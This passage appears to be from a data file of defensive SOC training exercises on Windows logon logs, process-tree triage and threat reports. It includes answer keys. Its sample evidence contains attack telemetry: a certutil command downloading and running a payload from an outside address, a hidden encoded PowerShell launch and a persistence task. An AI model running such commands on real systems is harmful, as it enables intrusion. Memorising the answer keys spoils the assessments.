          "Lesson 4: set retention from investigation needs, policy and legal or contractual rules, not from the disk you have today. The lesson's example is PCI DSS: at least 12 months of audit history with 3 months immediately available, using hot and archive tiers. Privacy also means deleting logs when the period ends.",
      },
      {
        id: "integrity",
        kind: "multi",
        lesson: 5,
        prompt:
          "The attacker's admin account cleared a log on one server. Which measures protect log integrity? Choose all that apply.",
        options: [
          { id: "forward", label: "Forward events to a central collector as they happen" },
          { id: "duties", label: "Give the log platform separate admin accounts with MFA, so the people running servers cannot delete logs" },
          { id: "worm", label: "Keep archives in write-once (WORM) or immutable storage" },
          { id: "hash", label: "Hash archived files and store the hashes somewhere else" },
          { id: "local", label: "Keep the logs only on the machine that produced them" },
          { id: "samedir", label: "Store each hash in the same folder as the file it protects" },
        ],
        answer: ["forward", "duties", "worm", "hash"],
        explanation:
          "Lesson 5: forward logs off the system so a deleted local copy is not the only one, split duties and apply least privilege, use immutable archives, and keep hashes apart from the files, because an attacker who can change a file could change a hash stored beside it. Keeping logs only on the machine is the first mistake listed.",
      },
      {
        id: "tamper",
        kind: "table",
        lesson: 5,
        prompt: "Match each tampering signal to what it means and the alert you set.",
        columns: ["Signal", "Meaning"],
        rows: [
          { id: "e1102", label: "Windows event 1102", cells: [{ id: "e1102", column: "Meaning" }] },
          { id: "e104", label: "Windows event 104", cells: [{ id: "e104", column: "Meaning" }] },
          { id: "quiet", label: "A log source stops sending, or volume suddenly drops", cells: [{ id: "quiet", column: "Meaning" }] },
          { id: "audit", label: "auditd running with -e 2", cells: [{ id: "audit", column: "Meaning" }] },
        ],
        options: [
          { id: "sec", label: "The Security log was cleared" },
          { id: "sys", label: "A log other than Security, such as System or Application, was cleared" },
          { id: "gap", label: "Possible tampering or a stopped logging service: alert on the silence" },
          { id: "lock", label: "Audit rules are locked until the next reboot" },
          { id: "ok", label: "Normal rotation, no action needed" },
        ],
        answer: { e1102: "sec", e104: "sys", quiet: "gap", audit: "lock" },
        explanation:
          "Lesson 5: attackers clear or alter logs (MITRE ATT&CK T1070, Indicator Removal). Event 1102 means the Security log was cleared and 104 means a log in System or Application was cleared. A source going quiet is a signal in itself, and auditd's immutable setting (-e 2) stops rules changing until a reboot.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "windows-security-logs",
    slug: "investigate-failed-logons",
    ticket: {
      id: "INC-4029",
      title: "Investigate Failed Logons",
      priority: "Normal",
      from: "Sam Okafor, Service Desk",
      request:
        "Overnight there were many failed logons on the file server FS01. Find out which accounts and sources were involved, and whether any logon succeeded.",
      requirements: [
        "Use the evidence on this page: Sam's note, the Security log extract and the firewall excerpt.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Sam's note",
        kind: "email",
        body:
          "Subject: Lots of failed logons on FS01 overnight\n\nHi,\nThe monitoring dashboard showed a burst of failed logons on the file server FS01 around 02:00 UTC on 2026-12-17. FS01 is reachable from the internet for remote administration. Its Security log is still at the default 20 MB size and the oldest event it holds is from 2026-12-16 21:40 UTC. I have not changed anything on the server. Can you tell me which accounts and sources were involved, and whether anyone got in?\nThanks, Sam",
      },
      {
        id: "events",
        title: "FS01 Security log extract (times in UTC, fields read from the event XML)",
        kind: "table",
        body:
          "Time | Event ID | Account | Logon type | Source address | Status / Sub status\n2026-12-16 22:05:11 | 4625 | j.patel | 2 | - | 0xC000006D / 0xC000006A\n2026-12-17 01:58:12 | 4625 | admin | 3 | 198.51.100.23 | 0xC000006D / 0xC0000064\n2026-12-17 01:58:14 | 4625 | administrator | 3 | 198.51.100.23 | 0xC000006D / 0xC0000064\n2026-12-17 01:58:16 | 4625 | backup | 3 | 198.51.100.23 | 0xC000006D / 0xC0000064\n2026-12-17 01:58:19 | 4625 | m.rossi | 3 | 198.51.100.23 | 0xC000006D / 0xC000006A\n2026-12-17 01:58:21 | 4625 | t.nguyen | 3 | 198.51.100.23 | 0xC000006D / 0xC000006A\n2026-12-17 01:58:24 | 4625 | a.khan | 3 | 198.51.100.23 | 0xC000006D / 0xC000006A\n2026-12-17 02:30:41 | 4625 | m.rossi | 3 | 198.51.100.23 | 0xC000006D / 0xC000006A\n2026-12-17 02:30:43 | 4625 | t.nguyen | 3 | 198.51.100.23 | 0xC000006D / 0xC000006A\n2026-12-17 02:30:45 | 4625 | a.khan | 3 | 198.51.100.23 | 0xC000006D / 0xC000006A\n2026-12-17 03:12:44 | 4624 | a.khan | 3 | 198.51.100.23 | -\n2026-12-17 03:12:46 | 4624 | a.khan | 10 | 198.51.100.23 | -",
      },
      {
        id: "firewall",
        title: "Edge firewall excerpt for FS01 (192.168.10.5), times in UTC",
        kind: "log",
        body:
          "2026-12-17 01:58:10 ALLOW SRC=198.51.100.23 DST=192.168.10.5 PROTO=TCP DPT=3389\n2026-12-17 02:30:39 ALLOW SRC=198.51.100.23 DST=192.168.10.5 PROTO=TCP DPT=3389\n2026-12-17 03:12:42 ALLOW SRC=198.51.100.23 DST=192.168.10.5 PROTO=TCP DPT=3389",
      },
    ],
    parts: [
      {
        id: "which-log",
        kind: "single",
        lesson: 1,
        prompt: "Sam wants to know who tried to log on. Which log do you open first?",
        options: [
          { id: "app", label: "Application, because the file server is an application host" },
          { id: "sec", label: "Security, because logons and failed logons are audit events" },
          { id: "sys", label: "System, because it records everything the server does" },
          { id: "ps", label: "Microsoft-Windows-PowerShell/Operational, because every logon starts PowerShell" },
        ],
        answer: "sec",
        explanation:
          "Lesson 1: the Security log holds the audit events, including logons. Looking only in Application and concluding \"nothing logged\" is a listed mistake. Say \"Security 4625\", not just \"4625\", because an event ID means something only with its log.",
      },
      {
        id: "event-ids",
        kind: "table",
        lesson: 2,
        prompt: "Match each event to what it records.",
        columns: ["Event", "Meaning"],
        rows: [
          { id: "e4624", label: "Security 4624", cells: [{ id: "e4624", column: "Meaning" }] },
          { id: "e4625", label: "Security 4625", cells: [{ id: "e4625", column: "Meaning" }] },
          { id: "e4740", label: "Security 4740", cells: [{ id: "e4740", column: "Meaning" }] },
          { id: "e1102", label: "Security 1102", cells: [{ id: "e1102", column: "Meaning" }] },
        ],
        options: [
          { id: "ok", label: "An account logged on successfully" },
          { id: "fail", label: "An account failed to log on" },
          { id: "lock", label: "An account was locked out" },
          { id: "clear", label: "The Security log was cleared" },
          { id: "created", label: "A user account was created" },
        ],
        answer: { e4624: "ok", e4625: "fail", e4740: "lock", e1102: "clear" },
        explanation:
          "Lesson 2: 4624 and 4625 are successful and failed logons, 4740 is a lockout and 1102 means the Security log was cleared, which is rarely routine. 4720 is the event for a created account.",
      },
      {
        id: "substatus",
        kind: "table",
        lesson: 2,
        prompt: "Read the Sub status codes in the extract. What does each one tell you about the account?",
        columns: ["Sub status", "Meaning"],
        rows: [
          { id: "s64", label: "0xC0000064", cells: [{ id: "s64", column: "Meaning" }] },
          { id: "s6a", label: "0xC000006A", cells: [{ id: "s6a", column: "Meaning" }] },
          { id: "s234", label: "0xC0000234", cells: [{ id: "s234", column: "Meaning" }] },
          { id: "s72", label: "0xC0000072", cells: [{ id: "s72", column: "Meaning" }] },
        ],
        options: [
          { id: "nouser", label: "The user name does not exist" },
          { id: "badpw", label: "The user name exists but the password is wrong" },
          { id: "locked", label: "The account is locked out" },
          { id: "disabled", label: "The account is disabled" },
          { id: "expired", label: "The logon time has expired" },
        ],
        answer: { s64: "nouser", s6a: "badpw", s234: "locked", s72: "disabled" },
        explanation:
          "Lesson 2: 0xC000006D is the general logon failure and the sub status gives the reason. In the extract, admin, administrator and backup do not exist, while m.rossi, t.nguyen and a.khan exist and had a wrong password.",
      },
      {
        id: "type3",
        kind: "single",
        lesson: 3,
        prompt:
          "The firewall shows the attacker connecting to port 3389 (Remote Desktop), yet the failed logons are logon type 3, not 10. What is the most likely reason?",
        options: [
          { id: "a", label: "The attacker used a file share, not Remote Desktop" },
          { id: "b", label: "Network Level Authentication authenticates before the session starts, so failed Remote Desktop attempts are logged as type 3" },
          { id: "c", label: "Type 3 means the password was sent in clear text" },
          { id: "d", label: "The log is wrong and should be ignored" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: with Network Level Authentication on, failed Remote Desktop attempts appear as logon type 3 because authentication happens before a session is created. Filtering only on type 10 would miss them. Type 8, not 3, is the clear-text network logon.",
      },
      {
        id: "pattern",
        kind: "single",
        lesson: 3,
        prompt:
          "No single account has more than two failures, yet one source has nine. Which pattern does this match, and how should you count it?",
        options: [
          { id: "a", label: "Brute force against one account; count failures per account" },
          { id: "b", label: "Password spraying, a few attempts across many accounts from one source; count per source as well as per account" },
          { id: "c", label: "Normal mistyped passwords; ignore it" },
          { id: "d", label: "An account lockout storm caused by a stale saved password on a phone" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: spraying tries one or a few passwords across many accounts, so counting per account hides it. The same source address across nine failures against six names, in two rounds, is the pattern. A stale phone password would fail one account repeatedly, not several from an internet address.",
      },
      {
        id: "findings",
        kind: "multi",
        lesson: 3,
        prompt: "Which findings does the extract support? Choose all that apply.",
        options: [
          { id: "source", label: "Nine failures came from one outside address, 198.51.100.23" },
          { id: "guess", label: "admin, administrator and backup do not exist on this server, so those were guessed names" },
          { id: "success", label: "a.khan logged on successfully from the same address after the failures" },
          { id: "patel", label: "j.patel's single failure from the console is the same attack" },
          { id: "none", label: "No account was affected because the failures were type 3" },
        ],
        answer: ["source", "guess", "success"],
        explanation:
          "Lessons 2 and 3: the sub status codes show which names do not exist, the source address links the failures, and the 4624 events for a.khan from the same address are the success after failures you most want to catch. j.patel's one failure was at the console (type 2) with no source, which is an ordinary mistyped password.",
      },
      {
        id: "after",
        kind: "single",
        lesson: 4,
        prompt:
          "a.khan's account signed in at 03:12 UTC. To find what the intruder ran next, which records do you check, and what must be on for them to exist?",
        options: [
          { id: "a", label: "Security 4688 process creation events and PowerShell 4104 script block events, matched by Logon ID. Command lines and script block logging must have been enabled beforehand" },
          { id: "b", label: "Security 4688 events, which always include the command line by default" },
          { id: "c", label: "Nothing can be found, because Windows does not record what runs after a logon" },
          { id: "d", label: "Security 4625 events, because they list each command typed" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: 4688 records new processes but shows the command line only if that policy is enabled, and 4104 records PowerShell code only if script block logging is on. Both are off or limited by default, so they must be enabled before an incident. The Logon ID from the 4624 ties the later events to that session.",
      },
      {
        id: "method",
        kind: "single",
        lesson: 5,
        prompt: "Which query best finds the failed and successful logons in the 01:00 to 05:00 UTC window on 17 December?",
        options: [
          { id: "a", label: "Get-WinEvent -LogName Security | Where-Object Id -eq 4625" },
          { id: "b", label: "Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624,4625; StartTime='2026-12-17T01:00:00'; EndTime='2026-12-17T05:00:00'}" },
          { id: "c", label: "Clear the Security log, wait, and read what appears" },
          { id: "d", label: "Open Event Viewer and scroll the whole Security log by eye" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: -FilterHashtable filters on the server side, so it is much faster than reading everything and filtering with Where-Object, and a set time window is part of a repeatable query. Clearing a log you are investigating destroys evidence.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 5,
        prompt: "Put the investigation in the order you would do it, starting before you change anything on FS01.",
        items: [
          { id: "note", label: "Write the note: events, accounts, sources, outcome, the exact queries, and what the logs could not show" },
          { id: "filter", label: "Filter the copy for 4624 and 4625 events and count them per account and per source" },
          { id: "window", label: "Set the time window in UTC, around the burst reported at about 02:00" },
          { id: "success", label: "Look for a 4624 from the same source and account, and read its logon type" },
          { id: "export", label: "Export the Security log to an .evtx evidence copy with wevtutil epl" },
        ],
        answer: ["export", "window", "filter", "success", "note"],
        explanation:
          "Lesson 5: export an evidence copy first, because the log is at its default 20 MB and a full log overwrites its oldest events. Then set the window in UTC, filter, follow the success and write the note, recording the exact queries so someone else can repeat them.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "windows-attack-telemetry-deep-dive",
    slug: "trace-the-process-tree-from-a-macro-alert",
    ticket: {
      id: "REQ-4062",
      title: "Trace the Process Tree from a Macro Alert",
      priority: "High",
      from: "Dana Okafor, SOC Lead",
      request:
        "The EDR flagged Word starting PowerShell on a finance laptop (FIN-LT-07). Walk the process tree, say what the telemetry shows, and tell us what to check on other hosts before anyone touches the laptop.",
      requirements: [
        "Use the evidence on this page: the EDR alert, the process tree and the domain controller and file server excerpts.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "alert",
        title: "EDR alert",
        kind: "note",
        body:
          "Alert: Office application spawned a script interpreter\nHost: FIN-LT-07 (finance laptop)\nUser: m.lopez\nTime: 2026-12-18 09:41 UTC\nSeverity: High\nNote: command-line capture is enabled on managed laptops. The user says she opened an invoice attachment from an email.",
      },
      {
        id: "tree",
        title: "Process tree on FIN-LT-07 (Sysmon event 1 / Security 4688)",
        kind: "table",
        body:
          "Time (UTC) | Parent | Process | User | Command line\n09:40:55 | explorer.exe | WINWORD.EXE | m.lopez | WINWORD.EXE \"C:\\Users\\m.lopez\\Downloads\\invoice-1187.docm\"\n09:41:02 | WINWORD.EXE | powershell.exe | m.lopez | powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0A... (about 1,800 characters)\n09:41:09 | powershell.exe | certutil.exe | m.lopez | certutil.exe -urlcache -f http://203.0.113.45/u.bin C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe\n09:41:14 | powershell.exe | u.exe | m.lopez | C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe\n09:43:30 | u.exe | schtasks.exe | m.lopez | schtasks.exe /create /tn \"OneDrive Sync Check\" /tr C:\\Users\\m.lopez\\AppData\\Local\\Temp\\u.exe /sc onlogon",
      },
      {
        id: "dc",
        title: "Domain controller and file server excerpt",
        kind: "log",
        body:
          "09:52:10 DC01 4769 Service ticket requested: account m.lopez, service svc-sql, encryption type 0x17\n09:52:11 DC01 4769 Service ticket requested: account m.lopez, service svc-backup, encryption type 0x17\n09:52:12 DC01 4769 Service ticket requested: account m.lopez, service svc-print, encryption type 0x17\n10:05:44 FS02 4624 Logon type 3, account m.lopez, source workstation FIN-LT-07\n10:08:02 FIN-LT-11 4624 Logon type 10, account m.lopez, source workstation FIN-LT-07\n10:08:20 FIN-LT-11 7045 New service installed: name \"WinUpdSvc\", started as LocalSystem",
      },
    ],
    parts: [
      {
        id: "anomaly",
        kind: "single",
        lesson: 1,
        prompt: "Looking at the process tree, which link in the chain is the strongest sign of trouble, and why?",
        options: [
          { id: "a", label: "WINWORD.EXE starting powershell.exe, hidden, with an encoded command. Word does not normally start a script interpreter, and the arguments hide intent" },
          { id: "b", label: "explorer.exe starting WINWORD.EXE, because Explorer should never open documents" },
          { id: "c", label: "powershell.exe appearing at all, because PowerShell is always malicious" },
          { id: "d", label: "schtasks.exe running, because only attackers create scheduled tasks" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: lineage is judged against what is normal. A Word document starting PowerShell is unusual, and hidden windows and -EncodedCommand are command-line signs worth attention. Explorer opening a document is normal, and alerting on every PowerShell start rather than the unusual parent or arguments is one of the lesson's common mistakes.",
      },
      {
        id: "logging",
        kind: "single",
        lesson: 1,
        prompt: "The tree shows full command lines. On a server where the same alert would show only that a program ran, what is missing?",
        options: [
          { id: "a", label: "Command-line logging for process creation. Event 4688 needs process creation auditing, and the command line is turned on separately in Group Policy" },
          { id: "b", label: "Nothing. Event 4688 always includes the command line" },
          { id: "c", label: "Credential Guard, which adds the command line to events" },
          { id: "d", label: "Script block logging, which is what records the parent process" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: without command-line logging a 4688 event shows a program ran but not what it was asked to do. The setting is Include command line in process creation events under Audit Process Creation. Remember that command lines can contain passwords, so those logs need protecting too.",
      },
      {
        id: "classify",
        kind: "table",
        lesson: 2,
        prompt: "Classify each signal by what it points to. Pick the category for each event.",
        columns: ["Signal", "Points to"],
        rows: [
          { id: "dc", label: "One account requests service tickets for several service accounts with encryption type 0x17 (event 4769)", cells: [{ id: "dc", column: "Points to" }] },
          { id: "lsass", label: "An unexpected process opens lsass.exe with broad access rights (Sysmon event 10)", cells: [{ id: "lsass", column: "Points to" }] },
          { id: "type10", label: "Logon type 10 from one workstation to another (event 4624)", cells: [{ id: "type10", column: "Points to" }] },
          { id: "task", label: "A new scheduled task is created (event 4698)", cells: [{ id: "task", column: "Points to" }] },
        ],
        options: [
          { id: "kerberoast", label: "Kerberoasting (credential access)" },
          { id: "harvest", label: "Credential harvesting from memory" },
          { id: "lateral", label: "Lateral movement" },
          { id: "persist", label: "Persistence" },
          { id: "lineage", label: "Process lineage only" },
        ],
        answer: { dc: "kerberoast", lsass: "harvest", type10: "lateral", task: "persist" },
        explanation:
          "Lessons 2 to 4: many 4769 requests with RC4 for different service accounts is the Kerberoasting signal, Sysmon 10 on LSASS shows who is reading sign-in secrets, workstation-to-workstation type 3 or 10 logons suggest lateral movement, and 4698 records a scheduled task, a persistence place.",
      },
      {
        id: "readings",
        kind: "multi",
        lesson: 3,
        prompt: "Which statements are supported by the evidence on this page? Choose all that apply.",
        options: [
          { id: "kerb", label: "m.lopez's account requested RC4 service tickets for three service accounts within three seconds, which fits Kerberoasting" },
          { id: "lateral", label: "m.lopez's account signed in to FS02 (type 3) and FIN-LT-11 (type 10) from FIN-LT-07, which fits lateral movement" },
          { id: "service", label: "A new service WinUpdSvc was installed on FIN-LT-11 shortly after the remote logon, which is how remote execution tools often work" },
          { id: "task", label: "The task \"OneDrive Sync Check\" runs a file from a Temp folder, so its name is not proof it is OneDrive" },
          { id: "allclear", label: "All activity is the user's own, because every event uses her account name" },
          { id: "noservice", label: "A type 3 logon to a file server is always proof of an attack" },
        ],
        answer: ["kerb", "lateral", "service", "task"],
        explanation:
          "Lessons 2 to 4: the 0x17 tickets, the logons from one workstation to others, the 7045 service install and a task that runs from Temp all match the signals in the lessons. A real user's account name does not make the activity hers, and the lesson warns that type 3 logons to file shares are common, so a single one is not proof.",
      },
      {
        id: "scope",
        kind: "multi",
        lesson: 3,
        prompt: "Dana asks what to check on other hosts. Which checks are right? Choose all that apply.",
        options: [
          { id: "logons", label: "Search 4624 type 3 and type 10 events for m.lopez and for FIN-LT-07 as the source, on every machine, using centralised logs" },
          { id: "services", label: "Look for event 7045 or 4697 new services around the same times" },
          { id: "autostart", label: "Compare the scheduled tasks, Run keys and WMI subscriptions on FIN-LT-11 and FS02 with a baseline" },
          { id: "dcs", label: "Check the Kerberos events on every domain controller, not only DC01" },
          { id: "wipe", label: "Wipe FIN-LT-07 straight away so that nothing can spread" },
          { id: "onlydest", label: "Look only at the destination machines and ignore the source" },
        ],
        answer: ["logons", "services", "autostart", "dcs"],
        explanation:
          "Lessons 2 to 4: follow the account and the source across machines, look for the service installs, compare autostart entries with a baseline and read every domain controller because requests are spread across several. Wiping the laptop first would destroy the evidence, and looking only at the destination misses the source, a common mistake.",
      },
      {
        id: "lolbin",
        kind: "single",
        lesson: 5,
        prompt: "certutil.exe is a Microsoft-signed tool, and here it ran with -urlcache -f against an external address. How do you judge it?",
        options: [
          { id: "a", label: "By context: its parent is PowerShell started by Word, the user is a finance employee, and it downloaded an executable to Temp from an external address, so treat it as abuse" },
          { id: "b", label: "It is safe, because Microsoft signed certutil" },
          { id: "c", label: "Block certutil for every user and every administrator and close the alert" },
          { id: "d", label: "Ask m.lopez whether she ran it, and close the alert if she says yes" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: the same tool can be administration or abuse, and the signals come from the parent, the user, the arguments and the destination. Trusting a binary because Microsoft signed it is a listed mistake, as is blocking a tool without knowing who legitimately needs it, or closing an alert after asking only the user.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 4,
        prompt: "Put the response to the persistence on FIN-LT-07 in the order you would do it.",
        items: [
          { id: "remove", label: "Remove the task and the program that created it, once it is confirmed not to be business software" },
          { id: "enumerate", label: "List scheduled tasks, Run keys, services and WMI subscriptions on the laptop" },
          { id: "record", label: "Record the process tree and event details as evidence and note where the task came from" },
          { id: "confirm", label: "Check the unfamiliar items against known business software and the baseline" },
          { id: "recheck", label: "Check the laptop and the other hosts again for the same items" },
        ],
        answer: ["record", "enumerate", "confirm", "remove", "recheck"],
        explanation:
          "Lesson 4: only remove an item after you have recorded it as evidence and confirmed it is not business software, and remove the program that created it as well as the item, or it comes back. Look at tasks, Run keys, services and WMI together, because checking only the Run key misses the others.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "threat-intelligence",
    slug: "use-a-threat-report",
    ticket: {
      id: "REQ-4033",
      title: "Use a Threat Report",
      priority: "Normal",
      from: "Aisha Rahman, Operations Director",
      request:
        "A vendor report describes a campaign aimed at our industry. Tell us whether it affects us, which of its indicators are worth the effort, and what to check in our logs.",
      requirements: [
        "Use the evidence on this page: the report extract, our environment and the log coverage note.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "report",
        title: "Vendor report REP-2026-114 (extract, marked TLP:AMBER)",
        kind: "note",
        body:
          "Campaign: invoice-themed intrusions against regional distributors.\nSummary for leaders: attackers in this campaign target distribution firms for ransom.\nHow it works: a phishing email carries a document that starts a script, which downloads a loader and later dumps credentials from LSASS. A scheduled task runs the loader from a user's temporary folder.\nIndicators:\n- Dropper SHA-256: 9f2c...e41a (one sample)\n- Command-and-control IP: 198.51.100.77 (hosted at a shared cloud provider)\n- Staging domain: update-check[.]example\n- Beacon uses the User-Agent string CorpSync/1.0 and the URL path /api/v2/ping\n- Credential dumping tool: a freely available tool, renamed on disk\nSource rating: B2. First seen: 2026-12-03.",
      },
      {
        id: "env",
        title: "Our environment",
        kind: "table",
        body:
          "Item | Detail\nSector | Regional distribution, 120 staff\nEmail | Cloud email with attachments allowed\nEndpoints | Windows laptops with an EDR agent\nLogs | Proxy logs kept 30 days; firewall logs kept 90 days; EDR network events kept 90 days\nSecurity team | Two analysts and a SIEM",
      },
      {
        id: "feed",
        title: "Free feed trial (one week in detect-only mode)",
        kind: "table",
        body:
          "Result | Matches\nConfirmed malicious | 3\nBenign (CDN, public DNS resolver and an update server) | 41\nUnknown | 9\nNote | Entries have no first-seen or expiry date. The provider does not say how the list is built.",
      },
    ],
    parts: [
      {
        id: "levels",
        kind: "table",
        lesson: 1,
        prompt: "Sort the parts of the report by the level of intelligence they are. Pick the level for each.",
        columns: ["Part of the report", "Level"],
        rows: [
          { id: "lead", label: "\"Attackers in this campaign target distribution firms for ransom\"", cells: [{ id: "lead", column: "Level" }] },
          { id: "campaign", label: "A phishing email, then a script, a loader and credential dumping, in that order", cells: [{ id: "campaign", column: "Level" }] },
          { id: "behaviour", label: "A scheduled task that runs a loader from a user's temporary folder", cells: [{ id: "behaviour", column: "Level" }] },
          { id: "raw", label: "The IP address, the domain and the file hash", cells: [{ id: "raw", column: "Level" }] },
        ],
        options: [
          { id: "strategic", label: "Strategic" },
          { id: "operational", label: "Operational" },
          { id: "tactical", label: "Tactical" },
          { id: "technical", label: "Technical" },
        ],
        answer: { lead: "strategic", campaign: "operational", behaviour: "tactical", raw: "technical" },
        explanation:
          "Lesson 1: strategic intelligence is for leaders, operational describes campaigns (who, when and how), tactical covers TTPs that help design detections, and technical is the raw data such as addresses, domains and hashes. The more technical it is, the faster it goes out of date.",
      },
      {
        id: "relevance",
        kind: "multi",
        lesson: 5,
        prompt: "Does the report affect us? Which of these relevance checks does the evidence support? Choose all that apply.",
        options: [
          { id: "sector", label: "We are a regional distributor, the sector the campaign targets" },
          { id: "email", label: "We allow email attachments and run Windows laptops, the entry route and the platform described" },
          { id: "logs", label: "Our proxy, firewall and EDR network logs let us search for the network indicators" },
          { id: "reliable", label: "The report is rated B2, a usually reliable source and probably true information, so it is worth acting on" },
          { id: "nothing", label: "A clean search would prove we are safe" },
          { id: "marketing", label: "The summary alone is enough evidence, so no checking is needed" },
        ],
        answer: ["sector", "email", "logs", "reliable"],
        explanation:
          "Lessons 1, 5 and 6: judge relevance by sector, software and region, and the source by its reliability and credibility (B2 is a usually reliable source and probably true information). Lesson 2 warns that no match is not proof of safety, and lesson 1 warns against treating a marketing summary as intelligence without evidence.",
      },
      {
        id: "pyramid",
        kind: "table",
        lesson: 3,
        prompt: "Place each indicator from the report on the Pyramid of Pain. Pick the level it belongs to.",
        columns: ["Indicator", "Level"],
        rows: [
          { id: "hash", label: "The dropper's SHA-256 hash", cells: [{ id: "hash", column: "Level" }] },
          { id: "ip", label: "198.51.100.77", cells: [{ id: "ip", column: "Level" }] },
          { id: "domain", label: "update-check.example", cells: [{ id: "domain", column: "Level" }] },
          { id: "artefact", label: "User-Agent CorpSync/1.0 with the path /api/v2/ping", cells: [{ id: "artefact", column: "Level" }] },
          { id: "ttp", label: "A script starting from an Office document and credential dumping from LSASS", cells: [{ id: "ttp", column: "Level" }] },
        ],
        options: [
          { id: "hashes", label: "Hash values (trivial)" },
          { id: "ips", label: "IP addresses (easy)" },
          { id: "domains", label: "Domain names (simple)" },
          { id: "artefacts", label: "Network or host artefacts (annoying)" },
          { id: "tools", label: "Tools (challenging)" },
          { id: "ttps", label: "TTPs (tough)" },
        ],
        answer: { hash: "hashes", ip: "ips", domain: "domains", artefact: "artefacts", ttp: "ttps" },
        explanation:
          "Lesson 3: from the bottom up the pyramid runs hash values, IP addresses, domain names, network and host artefacts, tools and TTPs. Denying a hash costs the attacker almost nothing, while detecting the behaviour forces them to change their whole method, so spend the effort towards the top.",
      },
      {
        id: "priority",
        kind: "single",
        lesson: 3,
        prompt: "You have a day. How should you split the effort between the report's indicators?",
        options: [
          { id: "a", label: "Search for the IP, domain and hash now because they are quick, and spend most of the time on behaviour detections such as a script started by an Office document and a task running from a temporary folder" },
          { id: "b", label: "Load only the hash into a blocklist, because hashes are the most precise" },
          { id: "c", label: "Skip the IP, domain and hash because the top of the pyramid replaces the bottom" },
          { id: "d", label: "Write one very broad rule that alerts on every PowerShell start" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a mature team uses all levels, cheap indicators for quick checks while they last and behaviour detections for lasting value. The lesson's common mistakes include spending all effort on hash lists, thinking the top replaces the bottom, and writing a rule so broad it fires on normal administration.",
      },
      {
        id: "handling",
        kind: "multi",
        lesson: 2,
        prompt: "How should the analysts handle the indicators? Choose all that apply.",
        options: [
          { id: "defang", label: "Write them defanged, for example update-check[.]example, when sharing or noting them" },
          { id: "context", label: "Record the source, first-seen date, confidence and an expiry date with each one" },
          { id: "shared", label: "Check that 198.51.100.77 is not shared hosting for legitimate sites before blocking it" },
          { id: "isolated", label: "Look up a suspicious URL with a reputation service, never by opening it on a normal work computer" },
          { id: "open", label: "Open the staging domain in a browser on a laptop to see what it hosts" },
          { id: "forever", label: "Keep every indicator on the blocklist for ever in case it comes back" },
        ],
        answer: ["defang", "context", "shared", "isolated"],
        explanation:
          "Lesson 2: defang indicators, give each one a date and an expiry, check it against what is normal before blocking (shared cloud hosting can serve innocent sites), and never open a suspicious URL on a normal work computer. Indicators kept forever fill the list with noise.",
      },
      {
        id: "feed",
        kind: "single",
        lesson: 6,
        prompt: "The free feed matched 3 confirmed malicious, 41 benign and 9 unknown events. What should happen to it?",
        options: [
          { id: "a", label: "Keep it in detect-only mode, do not let it block anything, ask the provider for its method and dates, and drop it if it stays noisy at the quarterly review" },
          { id: "b", label: "Switch it to blocking, because it found three real hits" },
          { id: "c", label: "Keep it, because a long list means high quality" },
          { id: "d", label: "Forward the whole feed to partner companies to show we use it" },
        ],
        answer: "a",
        explanation:
          "Lesson 6: most matches here were benign (a CDN, a public DNS resolver and an update server), the entries have no first-seen or expiry date, and the provider does not say how it is built. Test in detect-only mode, treat bulk lists as leads, and drop a feed that has not earned its place. Check the licence and any TLP label before sharing any feed.",
      },
      {
        id: "sharing",
        kind: "single",
        lesson: 4,
        prompt: "Aisha wants to forward the report to the trade association's public newsletter. It is marked TLP:AMBER. What is right?",
        options: [
          { id: "a", label: "Do not forward it publicly. TLP:AMBER limits it to your organisation and clients who need it, so ask the vendor first, and remove internal hostnames and usernames from anything that leaves" },
          { id: "b", label: "Forward it, because the indicators are only addresses" },
          { id: "c", label: "Forward it, but change the label to TLP:CLEAR" },
          { id: "d", label: "Forward it, because STIX is an open standard" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: the Traffic Light Protocol labels how far information may go. TLP:AMBER is your organisation and the clients who need it, and TLP:CLEAR is the only label with no limit. Check the label before you forward a report, and keep internal names out of anything shared.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 5,
        prompt: "Put the work of turning the report into checks in order.",
        items: [
          { id: "write", label: "Write up what you found, what you searched, how far back the logs go and your confidence, and recommend defences" },
          { id: "search", label: "Search the proxy, firewall and EDR logs back as far as they go for the IP, domain, User-Agent and path" },
          { id: "relevance", label: "Decide whether the report applies to us, from our sector, software and entry routes" },
          { id: "lead", label: "Treat any match as a lead: check whether the connection completed and what else the host did" },
          { id: "detect", label: "Turn the behaviours into detections, set an expiry on the indicator-based ones and note the ATT&CK technique each covers" },
        ],
        answer: ["relevance", "search", "lead", "detect", "write"],
        explanation:
          "Lesson 5: start with relevance, run indicator searches retrospectively, treat a match as a lead rather than a verdict, turn tactical content into behaviour detections, and write up the result with its limits. Our proxy logs cover only 30 days, so say that when you report no matches.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "query-languages-in-depth-kql-and-spl",
    slug: "answer-five-questions-from-the-logs",
    ticket: {
      id: "REQ-4065",
      title: "Answer Five Questions from the Logs",
      priority: "Normal",
      from: "Priya Nair, Head of Operations",
      request:
        "I need answers to five questions about last week's activity for Thursday's review. The SOC has Sentinel (KQL) and Splunk (SPL). Choose the query that answers each question correctly and cheaply, and fix the one that returned nothing.",
      requirements: [
